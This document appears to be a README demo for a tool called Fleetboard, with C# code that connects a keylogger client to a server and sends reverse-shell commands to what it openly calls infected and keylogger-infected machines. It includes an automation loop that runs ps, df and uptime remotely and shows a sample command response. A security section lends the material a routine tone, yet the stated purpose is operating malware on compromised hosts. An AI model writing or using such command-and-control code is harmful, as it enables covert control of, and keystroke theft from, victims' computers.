# Fleetboard Reverse Shell Demo

This demo shows how to use the reverse shell functionality in Fleetboard.

## Prerequisites

1. Fleetboard server running
2. Fleetboard agent with reverse shell capabilities
3. KeyLogger client configured to connect to the Fleetboard server

## Example Usage

### 1. Connect to Fleetboard

First, establish a connection from the KeyLogger client to the Fleetboard server:

```csharp
var fleetboardClient = new FleetboardClient(
    serverUrl: "ws://localhost:8080",
    token: "your-agent-token",
    rigName: "keylogger-machine-01"
);

await fleetboardClient.ConnectAsync();
```

### 2. Send Reverse Shell Command

To execute a command on the infected machine:

```csharp
// Execute 'ls -la' command
await fleetboardClient.SendReverseShellCommandAsync(
    sessionId: "session-123",
    command: "ls",
    args: new[] { "-la" }
);
```

### 3. Process Command Responses

The agent will process the command and return results:

```csharp
// The agent will send a response like:
{
    "type": "reverse-shell-response",
    "sessionId": "session-123",
    "stdout": "total 40\ndrwxr-xr-x  5 user user 4096 Jan 1 12:00 .\ndrwxr-xr-x  3 user user 4096 Jan 1 11:00 ..",
    "stderr": "",
    "exitCode": 0,
    "success": true
}
```

## Security Considerations

1. **Session Isolation**: Each command is tied to a specific session ID
2. **Command Validation**: All commands are validated before execution
3. **Timeout Protection**: Commands automatically timeout after 30 seconds
4. **Secure Communication**: All communication uses encrypted WebSocket connections

## Troubleshooting

### Common Issues

1. **Connection Failure**: Ensure the server URL and token are correct
2. **Command Execution Failure**: Check if the command exists in the system PATH
3. **Session Timeout**: Sessions automatically clean up after 30 minutes of inactivity

### Debugging Tips

1. **Enable Logging**: Check agent logs for command execution details
2. **Validate Commands**: Test commands locally before sending them remotely
3. **Monitor Sessions**: Use session IDs to track command execution flow

## Automation Example

Here's an example of how to automate reverse shell commands:

```csharp
public async Task ExecuteRemoteCommands()
{
    // List of commands to execute
    var commands = new[]
    {
        new { command = "ps", args = new[] { "aux" } },
        new { command = "df", args = new[] { "-h" } },
        new { command = "uptime", args = new string[0] }
    };

    foreach (var cmd in commands)
    {
        var sessionId = Guid.NewGuid().ToString();
        await fleetboardClient.SendReverseShellCommandAsync(
            sessionId: sessionId,
            command: cmd.command,
            args: cmd.args
        );
        
        // Wait for response or timeout
        await Task.Delay(5000);
    }
}
```

This demo shows the basic workflow for using Fleetboard's reverse shell capabilities to execute commands on keylogger-infected machines securely.